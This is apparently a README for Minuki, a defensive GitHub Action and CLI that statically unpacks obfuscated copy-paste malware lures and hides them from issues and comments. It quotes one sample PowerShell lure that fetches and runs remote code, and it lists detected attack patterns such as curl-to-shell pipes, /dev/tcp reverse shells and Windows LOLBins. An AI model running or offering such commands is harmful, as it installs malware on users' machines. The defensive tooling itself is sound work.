<p align="center">
  <img src="assets/icon.svg" alt="Tirion Minuki" width="96" height="96">
</p>

# Minuki Repo Shield

*見抜き — seeing right through a disguise.*

Minuki is an open-source Rust static command deobfuscator, CLI, and GitHub Action that catches obfuscated download-and-execute lures ("ClickFix", fake GitHub issue fixes, and malicious copy-paste one-liners) on issues, pull requests, reviews, and discussions.

## Why

A bot on GitHub got a friend to run an obfuscated `irm` command that downloaded an infostealer to his machine. If it can happen to someone as technically astute as him, it can happen to all of us. Minuki is backup for those days when we're distracted, tired or too burnt to see the pitfall.

Automated bots watch public repositories and reply to fresh issues with tailored messages asking the reader to paste an obfuscated PowerShell or shell one-liner, such as:

```text
iex (irm ("s{0}log.{1}" -f "ys","example"))
```

Minuki unfolds these commands statically without executing them or fetching remote URLs, hides or removes malicious replies from untrusted accounts, and writes defanged indicators and a ready-to-file Trust & Safety summary to the job summary.

## Quick Start

Add `.github/workflows/minuki.yml` to any public repository. Start with `dry-run: "true"` to review planned actions in the job summary before moderating anything; remove `dry-run` once the reports look right.

```yaml
name: Minuki Repo Shield

on:
  issue_comment:
    types: [created, edited]
  issues:
    types: [opened, edited]
  pull_request_target:
    types: [opened, edited]
  pull_request_review:
    types: [submitted, edited]
  pull_request_review_comment:
    types: [created, edited]
  discussion:
    types: [created, edited]
  discussion_comment:
    types: [created, edited]

permissions:
  contents: read
  issues: write
  pull-requests: write
  discussions: write

jobs:
  shield:
    runs-on: ubuntu-latest
    timeout-minutes: 5
    # Fast skip for repo owners, members, and collaborators
    # (minuki also enforces maintainer bypass internally).
    if: >-
      (github.event_name == 'issue_comment' && !contains(fromJSON('["OWNER","MEMBER","COLLABORATOR"]'), github.event.comment.author_association)) ||
      (github.event_name == 'pull_request_target' && !contains(fromJSON('["OWNER","MEMBER","COLLABORATOR"]'), github.event.pull_request.author_association)) ||
      (github.event_name == 'pull_request_review' && !contains(fromJSON('["OWNER","MEMBER","COLLABORATOR"]'), github.event.review.author_association)) ||
      (github.event_name == 'pull_request_review_comment' && !contains(fromJSON('["OWNER","MEMBER","COLLABORATOR"]'), github.event.comment.author_association)) ||
      (github.event_name == 'discussion' && !contains(fromJSON('["OWNER","MEMBER","COLLABORATOR"]'), github.event.discussion.author_association)) ||
      (github.event_name == 'discussion_comment' && !contains(fromJSON('["OWNER","MEMBER","COLLABORATOR"]'), github.event.comment.author_association)) ||
      (github.event_name == 'issues' && !contains(fromJSON('["OWNER","MEMBER","COLLABORATOR"]'), github.event.issue.author_association))
    steps:
      - name: Inspect and neutralize ClickFix / malware replies
        uses: tirion-tools/minuki@v0.5.3
        with:
          github-token: ${{ secrets.GITHUB_TOKEN }}
          dry-run: "true"
          critical-action: minimize
          block-user: "false"
```

Because this workflow never checks out repository or PR code, `pull_request_target` only inspects the webhook JSON payload.

## Inputs

| Input | Default | Description |
| --- | --- | --- |
| `github-token` | `${{ github.token }}` | Token for minimizing/deleting comments and closing/locking spam issues, PRs, or discussions. |
| `block-token` | `""` | Optional PAT with user/org blocking permission (`MINUKI_BLOCK_TOKEN`). Only used when `block-user: "true"`. |
| `critical-action` | `minimize` | Action for `Critical` comments from non-maintainers: `minimize` (safe default) or `delete`. |
| `block-user` | `"false"` | Opt-in automatic user/org blocking on `Critical` payloads from untrusted accounts. |
| `dry-run` | `"false"` | Report planned actions in the job summary without calling moderation APIs. |
| `deep-deobfuscate` | `"true"` | Run the bounded Airbus CERT `minusone` AST pass (PowerShell + JavaScript) on suspicious snippets. |
| `version` | `v0.5.3` | Release tag of the prebuilt Linux binary to download and SHA-256 verify. |

## Outputs

| Output | Description |
| --- | --- |
| `severity` | Effective severity (`info`, `low`, `medium`, `high`, `critical`). |
| `content_action` | Moderation action taken on the comment, issue, PR, review, or discussion. |
| `block_action` | User/org blocking outcome (`no_action`, `skipped_disabled`, `blocked_from_org:...`, etc.). |
| `author` | GitHub login of the inspected event author. |

## Moderation Behavior

| Verdict | Non-Maintainer (`NONE`, `FIRST_TIMER`, `FIRST_TIME_CONTRIBUTOR`) | Maintainer (`OWNER`, `MEMBER`, `COLLABORATOR`) |
| --- | --- | --- |
| **Critical** (obfuscated download-and-execute, encoded malicious shell, ClickFix lure + download, or untrusted `High` posted `< 90 s` after parent opened) | Minimize comment/review as `SPAM` (or delete comments with `critical-action: delete`); close and lock spam issues, PRs, and discussions. Block user only with `block-user: "true"`. | Bypassed (never deleted or blocked) |
| **High** (unobfuscated untrusted `curl \| sh` / `irm \| iex` or two-step download-then-run) | Minimize comment/review as `SPAM`; close and lock spam issues, PRs, and discussions for untrusted accounts; never auto-blocks. | Bypassed |
| **Medium / Low / Info** (including allowlisted official installers such as `rustup`, Homebrew, `uv`, Docker) | No action | No action |

## What It Detects

- **PowerShell:** `-f` format strings, backticks, `[char[]]` joins, UTF-16LE `-EncodedCommand`, `[ScriptBlock]::Create`, wildcard `gcm` lookups, unreadable/oversized Base64 literals, and (in the GitHub Action binary) bounded AST unfolding via Airbus CERT `minusone` including `GzipStream`/`DeflateStream` decompression and JavaScript `child_process` obfuscation.
- **POSIX & macOS:** `base64 -d | sh`, `xxd -r -p | sh`, ANSI-C hex quotes, quote/backslash/newline and empty-variable (`$@`, `$*`, `${x}`, `$()`) command splitting, `$IFS` separators, Bash brace expansion, globbed binary paths (`/???/c?rl`), process substitution (`bash <(curl ...)`), here-strings (`sh<<<$(curl ...)`), reverse-shell/interpreter one-liners (`/dev/tcp`, `nc`/`openssl` pipes, PHP/Perl/Ruby eval-fetch), two-step download-then-execute chains across code blocks or plain text, `osascript`, and Gatekeeper quarantine stripping (`xattr -d com.apple.quarantine`).
- **Windows LOLBins & FileFix:** `cmd` carets, `%COMSPEC%` slicing, `mshta`, `msiexec`, `certutil`, `bitsadmin`, `regsvr32`, `conhost --headless`, `finger.exe`, DNS-TXT cradles, public WebDAV UNC paths, and FileFix Explorer address-bar lures.
- **Unicode & HTML evasion:** bidirectional overrides, zero-width characters, Cyrillic/Greek homoglyphs (UTS #39), fullwidth ASCII operators, HTML `<pre>` entities, and split inline tags.

## Security & Trust

- **Static analysis only.** Never executes inspected commands and never fetches URLs found in comments.
- **Pure-Rust core.** `libminuki` compiles with `#![forbid(unsafe_code)]`, zero C/FFI dependencies, and zero network calls (~84 µs p99 across the 151-case corpus).
- **Verified release binaries.** The Action downloads `minuki-action-linux-x86_64`, verifies its SHA-256 checksum before running, and every release publishes SLSA build provenance attestations.
- **Zero telemetry.** No analytics, phone-home calls, or external services beyond GitHub's own moderation APIs when moderating.
- **Tested against real GitHub traffic.** Every release runs a pre-release validation gate across 21,362 real public GitHub comments from GH Archive (`0` false positives), a synthetic obfuscation matrix, sanitized MIT Atomic Red Team templates, and nightly `cargo-fuzz` passes up to 256 KiB.
- **Honest limits.** Stops copy-paste download-and-execute lures and ClickFix bots; it does not replace OS sandboxing, antivirus, or patching.

## Local CLI Usage

Prebuilt pure-Rust Linux binaries (`minuki-linux-x86_64`, zero C/FFI) are attached to every release, or build from source with Rust 1.88+:

```bash
cargo install --path crates/minuki-cli
minuki check 'iex (irm ("s{0}log.{1}" -f "ys","example"))'
minuki check --document --stdin < comment.md
```

## Documentation

- [docs/github-shield-setup.md](docs/github-shield-setup.md) — detailed Action setup, `MINUKI_BLOCK_TOKEN` permissions, and personal vs. org blocking.
- [docs/threat-watch.md](docs/threat-watch.md) — daily upstream threat watch and LOLBin coverage audit.
- [ARCHITECTURE.md](ARCHITECTURE.md) — shared `libminuki` engine and pipeline design.
- [ROADMAP.md](ROADMAP.md) — planned desktop clipboard guard (`minuki-desktop`) and email integration.
- [SECURITY.md](SECURITY.md) — vulnerability reporting and verification.
- [CHANGELOG.md](CHANGELOG.md) — release history.
- [tirion.tools/minuki/advisories](https://tirion.tools/minuki/advisories) — public detection and hardening log.

## License

GPL-3.0-or-later. See [LICENSE](LICENSE).
